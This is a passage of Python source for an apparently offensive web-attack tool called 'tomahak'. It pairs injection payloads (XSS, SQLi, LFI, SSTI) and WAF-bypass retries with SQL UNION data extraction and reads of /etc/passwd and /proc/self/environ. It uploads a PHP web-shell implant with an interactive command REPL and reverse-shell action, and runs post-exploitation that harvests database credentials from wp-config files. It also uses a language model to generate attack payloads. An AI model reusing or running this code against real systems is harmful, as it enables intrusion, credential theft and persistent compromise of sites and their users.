            except Exception:
                return
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "")
            if acao == origin or acao == "*":
                sev = "P2" if (acac.lower() == "true" and acao != "*") or acao == origin else "P3"
                self.st.add("cors", sev, f"ACAO reflects {origin} creds={acac or 'no'}", self.cfg.url)

    def _trace(self) -> None:
        try:
            r = self.http.go("TRACE", self.cfg.url)
            if r.status_code == 200 and "TRACE" in (r.text or ""):
                self.st.add("trace", "P4", "TRACE enabled", self.cfg.url)
        except Exception:
            pass

    def _paths(self) -> None:
        b = self.cfg.url.rstrip("/")
        a = self.http.get(b + "/").status_code
        c = self.http.get(b + "/./").status_code
        d = self.http.get(b + "/%2e/").status_code
        if len({a, c, d}) > 1:
            self.st.add("norm", "P3", f"path normalisation inconsistent ({a}/{c}/{d})", b)

    def _graphql(self) -> None:
        for p in ("/graphql", "/api/graphql", "/v1/graphql"):
            try:
                r = self.http.post(self.cfg.url + p, json.dumps({"query": "{__schema{types{name}}}"}),
                                   headers={"Content-Type": "application/json"})
            except Exception:
                continue
            if r.status_code == 200 and "__schema" in (r.text or ""):
                self.st.add("graphql", "P3", "introspection enabled", self.cfg.url + p)
                deep = "{__schema{types{fields{name type{fields{name type{fields{name}}}}}}}}"
                r2 = self.http.post(self.cfg.url + p, json.dumps({"query": deep}),
                                    headers={"Content-Type": "application/json"})
                LOG.info(f"deep query {len(r2.content)}b vs {len(r.content)}b")
                break

    def _xmlrpc(self) -> None:
        try:
            r = self.http.get(self.cfg.url + "/xmlrpc.php")
            if r.status_code == 405 or "XML-RPC" in (r.text or ""):
                self.st.add("xmlrpc", "P3", "xmlrpc.php reachable", self.cfg.url + "/xmlrpc.php")
        except Exception:
            pass

# ---------------------------------------------------------------- templates

class Tpl:
    """nuclei-lite YAML: id/info/requests[{method,path,headers,body,matchers}]"""

    def __init__(self, raw: str, path: Path):
        self.path = path
        self.d = raw
        self.id = raw.get("id") or path.stem
        self.name = (raw.get("info") or {}).get("name", self.id)
        self.sev = str((raw.get("info") or {}).get("severity", "info")).upper()
        self.reqs = raw.get("requests") or raw.get("http") or []
        self.cond = str((raw.get("info") or {}).get("matchers-condition") or
                        raw.get("matchers-condition") or "or").lower()

    def score(self) -> int:
        return {"P1": 4, "CRITICAL": 4, "HIGH": 3, "P2": 3, "MEDIUM": 2,
                "P3": 2, "LOW": 1, "INFO": 0}.get(self.sev, 1)


class TplEngine:
    def __init__(self, cfg: Cfg):
        self.cfg = cfg
        self.tpls: list[Tpl] = []
        self.version = ""

    def load(self) -> None:
        if not TPL_DIR.exists():
            return
        vf = TPL_DIR / ".version"
        self.version = vf.read_text().strip() if vf.exists() else "bundled"
        Agent.version = self.version
        try:
            import yaml
        except ImportError:
            LOG.err("pyyaml missing, templates disabled")
            return
        for p in TPL_DIR.rglob("*.y*ml"):
            try:
                d = yaml.safe_load(p.read_text())
                if isinstance(d, dict) and (d.get("requests") or d.get("http")):
                    self.tpls.append(Tpl(d, p))
            except Exception as e:
                LOG.dbg(f"template {p.name}: {e}")
        self.tpls.sort(key=lambda t: -t.score())
        LOG.info(f"{len(self.tpls)} templates (v{self.version})")

    def update(self) -> None:
        LOG.phase("update")
        TPL_DIR.mkdir(parents=True, exist_ok=True)
        try:
            m = requests.get(self.cfg.repo + "/manifest.json", timeout=30)
            m.raise_for_status()
            man = m.json()
        except Exception as e:
            LOG.err(f"manifest fetch failed: {e}"); return
        new_v = str(man.get("version", ""))
        if new_v and new_v == (TPL_DIR / ".version").read_text().strip() if (TPL_DIR / ".version").exists() else False:
            LOG.ok(f"already current ({new_v})"); return
        got = 0
        for item in man.get("templates", []):
            rel = item.get("path", "")
            if not rel or ".." in rel:
                continue
            try:
                r = requests.get(f"{self.cfg.repo}/{rel}", timeout=30)
                r.raise_for_status()
            except Exception as e:
                LOG.dbg(f"{rel}: {e}"); continue
            if item.get("sha256") and hashlib.sha256(r.content).hexdigest() != item["sha256"]:
                LOG.dbg(f"{rel}: checksum mismatch"); continue
            dest = TPL_DIR / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(r.content)
            got += 1
        if new_v:
            (TPL_DIR / ".version").write_text(new_v)
        LOG.ok(f"{got} templates updated -> v{new_v}")
        LOG.info(f"stored in {TPL_DIR}")

    def run(self, http: Http, st: Store, ag: Agent, base: str) -> None:
        if not self.tpls:
            return
        LOG.phase("templates")
        lo = {"P1": 1, "P2": 2, "P3": 3, "P4": 4, "INFO": 5,
              "CRITICAL": 1, "HIGH": 2, "MEDIUM": 3, "LOW": 4}.get(self.cfg.template_severity.upper(), 4)
        for t in self.tpls:
            if {"P1": 1, "P2": 2, "P3": 3, "P4": 4, "INFO": 5,
                "CRITICAL": 1, "HIGH": 2, "MEDIUM": 3, "LOW": 4}.get(t.sev, 5) > lo:
                continue
            for req in t.reqs[:3]:
                paths = req.get("path") or req.get("paths") or []
                if isinstance(paths, str):
                    paths = [paths]
                for raw in paths[:3]:
                    url = str(raw).replace("{{BaseURL}}", base.rstrip("/")) \
                                  .replace("{{RootURL}}", base.rstrip("/")) \
                                  .replace("{{Hostname}}", urllib.parse.urlparse(base).netloc)
                    try:
                        r = http.go(str(req.get("method", "GET")).upper(), url,
                                    data=req.get("body"),
                                    headers={k: str(v) for k, v in (req.get("headers") or {}).items()})
                    except Exception:
                        continue
                    if self._match(req.get("matchers") or [], r, req.get("matchers-condition", "or")):
                        sev = {"CRITICAL": "P1", "HIGH": "P1", "MEDIUM": "P2",
                               "LOW": "P3", "INFO": "P4"}.get(t.sev, "P3")
                        st.add("template", sev, f"{t.name} [{t.id}]", url)
                        ag.confirm(f"tpl:{t.id}")
                        break

    @staticmethod
    def _match(ms: list, r: requests.Response, cond: str) -> bool:
        if not ms:
            return False
        res = []
        for m in ms:
            ty = m.get("type", "word")
            part = (r.text or "")
            if m.get("part") == "header":
                part = json.dumps(dict(r.headers))
            if ty == "status":
                res.append(r.status_code in [int(x) for x in (m.get("status") or [])])
            elif ty == "word":
                ws = m.get("words") or []
                hit = [w in part for w in ws]
                res.append(all(hit) if m.get("condition") == "and" else any(hit))
            elif ty == "regex":
                res.append(any(re.search(x, part, re.I | re.S) for x in (m.get("regex") or [])))
            elif ty == "dsl":
                res.append(all(TplEngine._dsl(x, r) for x in (m.get("dsl") or [])))
        return all(res) if cond == "and" else any(res)

    @staticmethod
    def _dsl(expr: str, r: requests.Response) -> bool:
        e = expr.replace("contains(body,", "contains(").replace("contains(all_headers,", "contains(hdr(")
        e = e.replace("status_code", str(r.status_code))
        def contains(s, n=None):
            if n is None:
                return s in (r.text or "")
            return str(n).strip("'\"") in (r.text or "")
        def hdr(n):
            return json.dumps(dict(r.headers))
        def lenof(s):
            return len(s or "")
        try:
            return bool(eval(e, {"__builtins__": {}}, {"contains": contains, "hdr": hdr, "len": lenof}))
        except Exception:
            return False

# ---------------------------------------------------------------- injection

BUILTIN = [
    {"cls": "xss", "method": "GET", "url": "{BASE}/?s={PAYLOAD}", "payload": "<script>alert(MARK)</script>"},
    {"cls": "xss", "method": "GET", "url": "{BASE}/?q={PAYLOAD}", "payload": "\"><svg onload=alert(MARK)>"},
    {"cls": "sqli", "method": "GET", "url": "{BASE}/?id={PAYLOAD}", "payload": "1'"},
    {"cls": "sqli", "method": "GET", "url": "{BASE}/?id={PAYLOAD}", "payload": "1\"", },
    {"cls": "sqli", "method": "GET", "url": "{BASE}/?id={PAYLOAD}", "payload": "1) AND SLEEP(3)-- -"},
    {"cls": "lfi", "method": "GET", "url": "{BASE}/?page={PAYLOAD}", "payload": "../../../../etc/passwd"},
    {"cls": "lfi", "method": "GET", "url": "{BASE}/?file={PAYLOAD}", "payload": "../../../../etc/passwd"},
    {"cls": "redirect", "method": "GET", "url": "{BASE}/?redirect={PAYLOAD}", "payload": "https://thk.evil/"},
    {"cls": "ssti", "method": "GET", "url": "{BASE}/?name={PAYLOAD}", "payload": "{{7*7}}"},
    {"cls": "ssrf", "method": "GET", "url": "{BASE}/?url={PAYLOAD}", "payload": "http://127.0.0.1:80/"},
    {"cls": "info", "method": "GET", "url": "{BASE}/server-status", "payload": "", "marker": "Apache Server Status"},
    {"cls": "info", "method": "GET", "url": "{BASE}/robots.txt", "payload": "", "marker": "Disallow"},
]


class Inject:
    def __init__(self, cfg: Cfg, http: Http, st: Store, ag: Agent, venice: Venice):
        self.cfg, self.http, self.st, self.ag, self.ai = cfg, http, st, ag, venice
        self.queue: list[dict] = []

    def stage(self) -> None:
        LOG.phase("stage")
        ai: list[dict] = []
        if not self.cfg.no_ai and self.ai.key:
            got = self.ai.json_call(P_SYNTH, self.brief())
            if isinstance(got, list):
                ai = [g for g in got if isinstance(g, dict) and g.get("url") and "cls" in g]
        seen, out = set(), []
        for g in ai + BUILTIN:
            u = g.get("url", "").replace("{BASE}", self.cfg.url.rstrip("/"))
            if "{{BaseURL}}" in u:
                u = u.replace("{{BaseURL}}", self.cfg.url.rstrip("/"))
            if not u.startswith("http"):
                u = self.cfg.url.rstrip("/") + "/" + u.lstrip("/")
            k = (g.get("cls"), u)
            if k in seen:
                continue
            seen.add(k)
            g["url"] = u
            g.setdefault("method", "GET")
            g.setdefault("payload", "")
            g.setdefault("marker", "")
            out.append(g)
        # agent memory first: classes that worked before
        good = {c for c, _ in []} | {p["cls"] for p in self.ag.confirmed() if ":" not in p["k"]}
        out.sort(key=lambda g: (0 if g["cls"] in good else 1))
        self.queue = out[: self.cfg.max_payloads]
        LOG.info(f"{len(self.queue)} payloads staged ({len(ai)} from model)")

    def brief(self) -> str:
        return json.dumps({
            "target": self.cfg.url, "stack": self.ag.stack(), "waf": self.http.waf,
            "title": getattr(self, "_title", ""), "endpoints": self.ag.endpoints()[-25:],
            "creds": self.ag.creds()[:5],
            "findings": [{"sev": f["sev"], "title": f["title"]} for f in self.st.findings[-25:]],
        }, indent=1)

    def run(self) -> None:
        LOG.phase("inject")
        for g in self.queue:
            cls, url = g["cls"], g["url"]
            m = MARK + rnd(6)
            base_payload = (g.get("payload") or "").replace("MARK", m)
            known = self.ag.good(cls)
            vs = variants(base_payload, cls)
            vs.sort(key=lambda x: (0 if x[0] in known else 1))
            found = None
            tries = 0
            for label, pl in vs:
                if found or tries >= 14:
                    break
                for hl, hdrs in WAF_HEADER_SETS:
                    tries += 1
                    try:
                        r = self._send(g, url, pl, hdrs)
                    except Exception as e:
                        LOG.dbg(f"{cls} {label}: {e}"); break
                    if blocked(r):
                        LOG.dbg(f"{cls} {label}/{hl} blocked")
                        if tries >= 14:
                            break
                        continue
                    ev = self._detect(r, g, pl, m)
                    if ev:
                        found = (label, hl, pl, ev)
                        self.ag.learn(cls, label); self.ag.learn(cls, hl)
                        break
                    if not blocked(r):
                        break
            if not found:
                continue
            label, hl, pl, ev = found
            self.ag.confirm(cls, ev)
            pr = self.st.proof(cls, url, pl, ev, f"{label}+{hl}")
            self.st.add(cls, "P1" if cls in ("sqli", "rce") else "P2",
                        f"{cls.upper()} at {urllib.parse.urlparse(url).path}", url, str(ev)[:200])
            self.st.save(f"proof-{cls}-{rnd(4)}.html", (ev if isinstance(ev, str) else json.dumps(ev))[:100000])
            if cls == "sqli":
                self.sqldump(pr)
            elif cls == "lfi":
                self.lfiread(pr)

    def _send(self, g: dict, url: str, pl: str, hdrs: dict) -> requests.Response:
        u = url.replace("{PAYLOAD}", pl)
        if g["method"].upper() == "POST":
            base, _, qs = u.partition("?")
            return self.http.post(base, qs, headers=hdrs)
        return self.http.get(u, headers=hdrs)

    def _detect(self, r: requests.Response, g: dict, pl: str, m: str):
        body = r.text or ""
        marker = g.get("marker") or m
        if marker and marker in body:
            return body[max(0, body.find(marker) - 120): body.find(marker) + 200]
        if g["cls"] == "sqli":
            hit = SQL_RE.search(body)
            if hit:
                return body[max(0, hit.start() - 150): hit.end() + 150]
        if g["cls"] == "lfi" and "root:x:0:0" in body:
            return [l for l in body.splitlines() if "root:x:0:0" in l][:3]
        if g["cls"] == "redirect" and r.history:
            host = urllib.parse.urlparse(self.cfg.url).netloc
            if urllib.parse.urlparse(r.url).netloc != host:
                return r.url
        if g["cls"] == "ssti" and "49" in body:
            return "49 evaluated"
        return None

    def sqldump(self, pr: dict) -> None:
        LOG.hit("SQLi extraction")
        cols = [("version", "@@version"), ("user", "user()"), ("db", "database()")]
        for name, expr in cols:
            for n in (3, 4, 5, 2):
                pl = "' UNION SELECT " + ",".join(["NULL"] * (n - 1)) + f",{expr}-- -"
                pl = f"' UNION SELECT " + ",".join([expr] + ["NULL"] * (n - 1)) + "-- -"
                try:
                    r = self._send(pr, pr["url"], pl, {})
                except Exception:
                    continue
                if blocked(r):
                    continue
                m = re.search(r"([\w.@-]{2,64})\s*$", (r.text or "").strip()[:4000], re.M)
                if r.status_code == 200 and len(r.text) > 0:
                    val = self._grab(r.text, expr)
                    if val:
                        self.st.dumps.append({"k": name, "v": val})
                        self.ag.set_stack(f"db_{name}", val)
                        LOG.ok(f"{name} = {val}")
                        break
        tabs = "' UNION SELECT GROUP_CONCAT(table_name),NULL,NULL FROM information_schema.tables-- -"
        try:
            r = self._send(pr, pr["url"], tabs, {})
            if r.status_code == 200 and "information_schema" in r.text:
                self.st.save("sqli-tables.txt", r.text[:200000])
                self.st.dumps.append({"k": "tables", "v": "see sqli-tables.txt"})
        except Exception:
            pass

    @staticmethod
    def _grab(body: str, expr: str) -> str:
        for line in body.splitlines():
            line = line.strip()
            if re.fullmatch(r"[\w.\-@]{3,64}", line) and not line.isdigit():
                return line
        return ""

    def lfiread(self, pr: dict) -> None:
        LOG.hit("LFI read")
        depth = pr["payload"].count("../") or 4
        for f in ("/etc/passwd", "/etc/hostname", "/proc/self/environ", "/etc/hosts"):
            pl = "../" * depth + f.lstrip("/")
            try:
                r = self._send(pr, pr["url"], pl, {})
            except Exception:
                continue
            if r.status_code == 200 and len(r.text) > 10 and "No such file" not in r.text:
                self.st.save("lfi-" + f.replace("/", "_"), r.text[:400000])
                self.st.dumps.append({"k": "lfi", "v": f})
                LOG.ok(f"read {f} ({len(r.content)}b)")

# ---------------------------------------------------------------- implant

IMPLANT_TPL = (Path(__file__).parent / "persephrakshell.php")


class Shell:
    def __init__(self, cfg: Cfg, http: Http, ag: Agent):
        self.cfg, self.http, self.ag = cfg, http, ag
        self.url = ""
        self.token = ""

    def deploy(self, upload_url: str, dest_url: str, php: str) -> bool:
        tok = secrets.token_hex(12)
        body = php.replace("__THK_TOKEN__", tok)
        name = f"persephrakshell_{rnd(5)}.php"
        files = {"f": (name, body.encode(), "application/php")}
        try:
            r = self.http.go("POST", upload_url, files=files,
                             data={"d": dest_url} if dest_url else None)
        except Exception as e:
            LOG.err(f"implant upload: {e}"); return False
        shell_url = (dest_url.rstrip("/") + "/" + name) if dest_url else upload_url.rsplit("/", 1)[0] + "/" + name
        try:
            probe = self.http.get(f"{shell_url}?k={tok}&a=info")
            d = json.loads(probe.text)
        except Exception as e:
            LOG.err(f"implant verify: {e}"); return False
        if not d.get("ok"):
            LOG.err("implant did not answer"); return False
        self.url, self.token = shell_url, tok
        self.ag.set_shell(shell_url, tok)
        LOG.ok(f"implant live: {shell_url}")
        info = d.get("d") or {}
        LOG.info(f"{info.get('user')}@{info.get('uname')} cwd={info.get('cwd')}")
        self.cfg.out.joinpath("implant.txt").write_text(f"{shell_url}?k={tok}\n")
        return True

    def attach(self, url: str, token: str) -> bool:
        try:
            r = self.http.get(f"{url}?k={token}&a=info")
            if json.loads(r.text).get("ok"):
                self.url, self.token = url, token
                LOG.ok(f"attached: {url}"); return True
        except Exception:
            pass
        LOG.err("attach failed"); return False

    def call(self, action: str, **kw) -> dict:
        if not self.url:
            return {"ok": False, "d": "no shell"}
        p = {"a": action, "k": self.token, **kw}
        try:
            r = self.http.get(self.url, params=p)
            return json.loads(r.text)
        except Exception as e:
            return {"ok": False, "d": str(e)}

    def upload(self, local: Path, dest: str) -> bool:
        try:
            with open(local, "rb") as fh:
                r = self.http.go("POST", self.url, files={"f": (local.name, fh)},
                                 data={"k": self.token, "a": "upload", "d": dest})
            return json.loads(r.text).get("ok", False)
        except Exception as e:
            LOG.err(str(e)); return False

    def download(self, remote: str, dest: Path) -> bool:
        d = self.call("read", p=remote)
        if not d.get("ok"):
            return False
        dest.write_bytes(base64.b64decode(d["d"]["b64"]))
        return True

    def repl(self) -> None:
        LOG.phase("interactive")
        print(col("  commands: exec ls read put get db suid find info shell raw exit", C.D))
        cwd = "/"
        while True:
            try:
                line = input(col(f"thk:{cwd}$ ", C.CYN, C.B)).strip()
            except (EOFError, KeyboardInterrupt):
                print(); return
            if not line:
                continue
            if line in ("exit", "quit"):
                return
            if line.startswith("!"):
                print(subprocess.run(line[1:], shell=True, capture_output=True, text=True).stdout)
                continue
            cmd, _, rest = line.partition(" ")
            if cmd in ("exec", "raw"):
                d = self.call("exec", c=rest)
            elif cmd == "ls":
                d = self.call("ls", p=(cwd if not rest else
                                       (rest if rest.startswith("/") else cwd.rstrip("/") + "/" + rest)))
            elif cmd == "read":
                d = self.call("read", p=rest if rest.startswith("/") else cwd.rstrip("/") + "/" + rest)
                if d.get("ok"):
                    print(base64.b64decode(d["d"]["b64"]).decode(errors="replace")[:20000])
                continue
            elif cmd == "put":
                a, _, b = rest.partition(" ")
                print("ok" if self.upload(Path(a), b or cwd) else "fail")
                continue
            elif cmd == "get":
                p = rest if rest.startswith("/") else cwd.rstrip("/") + "/" + rest
                out = self.cfg.out / Path(p).name
                print("ok" if self.download(p, out) else "fail")
                continue
            elif cmd == "db":
                d = self.call("db", q=rest)
            elif cmd == "suid":
                d = self.call("suid")
            elif cmd == "find":
                d = self.call("find", pat=rest or "*", p=cwd)
            elif cmd == "info":
                d = self.call("info")
            elif cmd == "shell":
                ip, _, port = rest.partition(" ")
                d = self.call("revshell", ip=ip, port=port)
            else:
                d = self.call("exec", c=line)
            out = d.get("d")
            if isinstance(out, (list, dict)):
                print(json.dumps(out, indent=1)[:20000])
            else:
                print(str(out)[:20000])
            if cmd == "cd" and rest:
                cwd = rest

# ---------------------------------------------------------------- post-ex

UPLOAD_HINTS = ["/wp-content/uploads/", "/wp-content/", "/uploads/", "/images/", "/media/",
                "/assets/", "/files/", "/tmp/", "/var/www/html/"]


class PostEx:
    def __init__(self, cfg: Cfg, http: Http, st: Store, ag: Agent, shell: Shell):
        self.cfg, self.http, self.st, self.ag, self.shell = cfg, http, st, ag, shell

    def find_writable(self) -> list[str]:
        cands = [h for h in UPLOAD_HINTS if h in " ".join(self.ag.endpoints())]
        if self.cfg.url.rstrip("/").endswith("html") or True:
            cands += [self.cfg.url.rstrip("/") + "/"]
        return list(dict.fromkeys(cands))[:6]

    def deploy_implant(self) -> bool:
        src = self.cfg.shell or IMPLANT_TPL
        if not src.exists():
            LOG.err(f"implant missing: {src}")
            return False
        php = src.read_text()
        for base in self.find_writable():
            url = base if base.endswith("/") else base + "/"
            try:
                if self.http.get(url).status_code not in (200, 301, 302, 403):
                    continue
            except Exception:
                continue
            LOG.info(f"trying {url}")
            if self.shell.deploy(url, url, php):
                self.st.add("rce", "P1", f"implant deployed {self.shell.url}", self.shell.url)
                return True
        return False

    def auto(self) -> None:
        if not self.shell.url:
            return
        LOG.phase("post-ex")
        info = self.shell.call("info").get("d") or {}
        if isinstance(info, dict):
            self.st.add("host", "P3", f"shell as {info.get('user')} on {info.get('os')}",
                        self.shell.url, info.get("uname"))
            self.ag.set_stack("host_user", info.get("user"))
            self.ag.set_stack("host_os", info.get("os"))
        suid = self.shell.call("suid").get("d") or ""
        if suid:
            self.st.add("privesc", "P2", "SUID binaries enumerated", self.shell.url, suid[:400])
            self.st.save("suid.txt", suid)
        if info.get("user") == "root" or (isinstance(info.get("uid"), int) and info["uid"] == 0):
            self.st.add("privesc", "P1", "shell already root", self.shell.url)
        env = self.shell.call("exec", c="env; cat /etc/passwd 2>/dev/null | head -20").get("d", {}).get("out", "")
        if env:
            self.st.save("env-passwd.txt", env)
        cfgfiles = self.shell.call("find", pat="wp-config.php", p=info.get("cwd", "/var/www")).get("d") or []
        for f in cfgfiles[:3]:
            d = self.shell.call("read", p=f).get("d")
            if d:
                txt = base64.b64decode(d["b64"]).decode(errors="replace")
                self.st.save("config-" + Path(f).name, txt)
                for m in re.finditer(r"DB_(?:USER|PASSWORD)['\"],\s*['\"]([^'\"]+)", txt):
                    self.ag.add_cred("db", m.group(1), f)
        self.st.save("postex-report.json", json.dumps({"info": info, "suid": suid}, indent=1))


# ---------------------------------------------------------------- chain

@dataclass
class Node:
    id: str
    fn: Callable
    needs: list[str] = field(default_factory=list)
    gives: list[str] = field(default_factory=list)


class Chain:
    def __init__(self):
        self.nodes: list[Node] = []

    def add(self, *a, **kw) -> None:
        self.nodes.append(Node(*a, **kw))

    def run(self, ctx: dict, only: list[str], skip: list[str]) -> dict:
        done = set(ctx)
        for n in self.nodes:
            if only and n.id not in only:
                continue
            if n.id in skip:
                LOG.dbg(f"skip {n.id}"); continue
            miss = [r for r in n.needs if r not in done]
            if miss:
                LOG.dbg(f"{n.id}: unmet {miss}"); continue
            try:
                n.fn()
                done.update(n.gives)
                done.add(n.id)
            except SystemExit:
                raise
            except Exception as e:
                LOG.err(f"{n.id}: {e}")
                if n.id in ("recon", "baseline"):
                    raise
        return ctx

# ---------------------------------------------------------------- report

class Report:
    def __init__(self, cfg: Cfg, st: Store, http: Http, ag: Agent, venice: Venice, tpl: TplEngine):
        self.cfg, self.st, self.http, self.ag, self.ai, self.tpl = cfg, st, http, ag, venice, tpl

    def write(self) -> None:
        stamp = datetime.datetime.now().strftime("%Y-%m-%d")
        base = self.cfg.out / f"report({stamp})"
        n = 1
        while base.with_suffix(".txt").exists() or base.with_suffix(".json").exists():
            base = self.cfg.out / f"report({stamp})-{n}"; n += 1
        self._txt(base.with_suffix(".txt"))
        base.with_suffix(".json").write_text(json.dumps({
            "tool": TOOL, "version": VERSION, "target": self.cfg.url, "when": now(),
            "findings": self.st.findings, "proofs": self.st.proofs, "dumps": self.st.dumps,
            "stack": self.ag.stack(), "agent": str(self.ag.path or ""),
            "requests": len(self.http.history), "errors": LOG.errs,
        }, indent=1))
        self._html(base.with_suffix(".html"))
        LOG.ok(f"report: {base.with_suffix('.txt')}")

    def _txt(self, p: Path) -> None:
        L = [f"{TOOL} v{VERSION} report", "=" * 60,
             f"Target     : {self.cfg.url}",
             f"When       : {now()}",
             f"Operator   : {os.environ.get('USER', 'unknown')}",
             f"Proxy      : {', '.join(self.cfg.proxies) or 'direct'}",
             f"WAF        : {self.http.waf or 'none seen'}",
             f"Model      : {self.ai.model} ({self.ai.calls} calls)",
             f"Templates  : {len(self.tpl.tpls)} v{self.tpl.version}",
             f"Agent      : {self.ag.path or 'off'} (run {self.ag.data.get('runs')})",
             f"Requests   : {len(self.http.history)}", ""]
        tally = {}
        for f in self.st.findings:
            tally[f["sev"]] = tally.get(f["sev"], 0) + 1
        L.append("SEVERITY: " + "  ".join(f"{k}={v}" for k, v in sorted(tally.items())) or "none")
        L.append("")
        for sec, rows in (("STACK", [f"{k}: {v}" for k, v in self.ag.stack().items()]),
                          ("ENDPOINTS", self.ag.endpoints()),
                          ("CREDENTIALS", [f"{c['u']}:{c['p']} ({c['src']})" for c in self.ag.creds()])):
            L += [f"-- {sec} " + "-" * 40] + [f"  {r}" for r in rows] + [""]
        L += ["-- FINDINGS " + "-" * 40]
        for f in self.st.findings:
            L += [f"[{f['sev']}] {f['title']}", f"      {f['url']}", f"      ev: {str(f['ev'])[:300]}", ""]
        L += ["-- PROOFS " + "-" * 42]
        for pr in self.st.proofs:
            L += [f"{pr['cls'].upper()} {pr['url']}", f"  payload: {pr['payload']}",
                  f"  bypass : {pr['bypass']}", f"  ev     : {str(pr['ev'])[:400]}", ""]
        if self.st.dumps:
            L += ["-- EXTRACTED " + "-" * 38]
            L += [f"{d['k']}: {str(d['v'])[:300]}" for d in self.st.dumps] + [""]
        if self.st.proofs and not self.cfg.no_ai:
            L += ["-- AI POST-AUDIT " + "-" * 34, self.ai.chat(P_AUDIT, self._brief()), ""]
        L += ["-- REQUEST LOG " + "-" * 37]
        L += [f"{h['t']} {h['m']} {h['s']} {h['len']}b {h['dt']}s {h['u']}" for h in self.http.history[-500:]]
        if LOG.errs:
            L += ["", "-- ERRORS " + "-" * 42] + LOG.errs
        p.write_text("\n".join(L))

    def _brief(self) -> str:
        return json.dumps({"target": self.cfg.url, "stack": self.ag.stack(),
                           "proofs": [{"c": p["cls"], "u": p["url"], "p": p["payload"]} for p in self.st.proofs],
                           "findings": [{"s": f["sev"], "t": f["title"]} for f in self.st.findings]})[:14000]

    def _html(self, p: Path) -> None:
        rows = "".join(
            f"<tr class='{f['sev']}'><td>{f['sev']}</td><td>{html.escape(f['title'])}</td>"
            f"<td>{html.escape(f['url'])}</td><td><code>{html.escape(str(f['ev'])[:400])}</code></td></tr>"
            for f in self.st.findings)
        p.write_text(f"""<!doctype html><meta charset=utf-8><title>{TOOL} {html.escape(self.cfg.url)}</title>
<style>body{{font:14px/1.5 ui-monospace,monospace;background:#0d1117;color:#c9d1d9;margin:0;padding:24px}}
h1{{font-size:18px}}table{{width:100%;border-collapse:collapse}}
td,th{{border-bottom:1px solid #21262d;padding:6px 8px;text-align:left;vertical-align:top}}
th{{color:#8b949e;font-weight:600}}.P1{{color:#ff7b72}}.P2{{color:#f0883e}}.P3{{color:#d29922}}.P4{{color:#8b949e}}
code{{color:#79c0ff;word-break:break-all}}.meta{{color:#8b949e}}</style>
<h1>{TOOL} v{VERSION}</h1>
<p class=meta>{html.escape(self.cfg.url)} &middot; {now()} &middot; {len(self.http.history)} requests
&middot; WAF: {self.http.waf or 'none'}</p>
<table><tr><th>Sev</th><th>Title</th><th>URL</th><th>Evidence</th></tr>{rows}</table>""")

P_ANALYST = """You are a senior web pentester. Given recon JSON, return a JSON array of
{"cls","url","why","sev"} attack hypotheses ordered by likelihood. cls in
xss,sqli,lfi,redirect,ssrf,ssti,xxe,cmdi,idor,csrf,upload,auth. Use only endpoints that exist
in the evidence. No prose."""
P_SYNTH = """You are a payload engineer. Return a JSON array of
{"cls","method","url","payload","marker"}. url is absolute with a literal {PAYLOAD} slot.
payload must embed the marker string (use MARK as placeholder). Prefer the detected stack.
No prose."""
P_AUDIT = """You are a pentest lead. Given findings and proofs, write a short technical
post-audit: what the chain implies, blast radius, and what to verify manually. Plain text."""


def build_chain(cfg, rec, aud, inj, post, shell, tpl, http, st, ag) -> Chain:
    ch = Chain()
    ch.add("baseline", rec.baseline, [], ["root"])
    ch.add("fingerprint", rec.fingerprint, ["root"], ["stack"])
    ch.add("harvest", rec.harvest, ["root"], ["assets"])
    ch.add("probe", rec.probe, ["root"], ["endpoints"])
    ch.add("audit", aud.run, ["root"], ["audit"])
    if cfg.templates:
        ch.add("templates", lambda: tpl.run(http, st, ag, cfg.url), ["root"], ["tpl"])
    ch.add("decide", rec.decide, ["stack"], ["stack2"])
    ch.add("stage", inj.stage, ["stack"], ["payloads"])
    ch.add("inject", inj.run, ["payloads"], ["vulns"])
    if cfg.pwn or cfg.implant:
        ch.add("implant", post.deploy_implant, ["vulns"], ["shell"])
    ch.add("postex", post.auto, ["shell"], ["postex"])
    return ch


def parse(argv: list[str]) -> Cfg:
    p = argparse.ArgumentParser(prog="tomahak", description=f"{TOOL} v{VERSION}")
    p.add_argument("--url", help="target base URL")
    p.add_argument("--cookie"); p.add_argument("--auth")
    p.add_argument("--header", action="append", default=[], metavar="K:V")
    p.add_argument("--proxy", action="append", default=[], metavar="URL")
    p.add_argument("--burp", action="store_true", help="proxy via 127.0.0.1:8080")
    p.add_argument("--proxy-chain", action="store_true", help="rotate proxies on failure")
    p.add_argument("--no-proxy", action="store_true")
    p.add_argument("--pause", action="store_true", help="confirm each request (Burp stepping)")
    p.add_argument("--verify", action="store_true", help="verify TLS")
    p.add_argument("--ca", help="custom CA bundle")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--rate", type=float, default=2.0)
    p.add_argument("--max-payloads", type=int, default=25)
    p.add_argument("--out", default=".")
    p.add_argument("--dump-dir")
    p.add_argument("--key", default=os.environ.get("VENICE_API_KEY", ""))
    p.add_argument("--model", default=MODELS[0])
    p.add_argument("--no-ai", action="store_true")
    p.add_argument("--yes", action="store_true")
    p.add_argument("--quiet", action="store_true")
    p.add_argument("--session")
    p.add_argument("--agent"); p.add_argument("--no-agent", action="store_true")
    p.add_argument("--shell", help="implant file to deploy")
    p.add_argument("--implant", action="store_true", help="deploy implant on RCE")
    p.add_argument("--connect", metavar="URL?k=TOKEN")
    p.add_argument("-i", "--interactive", action="store_true")
    p.add_argument("--exec", dest="onexec", metavar="CMD")
    p.add_argument("--lhost"); p.add_argument("--lport", type=int, default=0)
    p.add_argument("--pwn", action="store_true", help="full chain to implant")
    p.add_argument("--no-templates", dest="templates", action="store_false")
    p.add_argument("--template-severity", default="low")
    p.add_argument("--update", action="store_true")
    p.add_argument("--repo", default=DEFAULT_REPO)
    p.add_argument("--only", action="append", default=[])
    p.add_argument("--skip", action="append", default=[])
    a = p.parse_args(argv)
    cfg = Cfg()
    for k, v in vars(a).items():
        setattr(cfg, k, v)
    cfg.out = Path(a.out); cfg.dump_dir = Path(a.dump_dir) if a.dump_dir else None
    cfg.agent_file = Path(a.agent) if a.agent else None
    cfg.shell = Path(a.shell) if a.shell else None
    cfg.headers = [(h.split(":", 1)[0].strip(), h.split(":", 1)[1].strip()) for h in a.header if ":" in h]
    cfg.proxies = list(a.proxy)
    if cfg.burp and not any("8080" in x for x in cfg.proxies):
        cfg.proxies.append("http://127.0.0.1:8080")
    if a.url:
        cfg.url = a.url if "://" in a.url else "https://" + a.url
        cfg.url = cfg.url.rstrip("/")
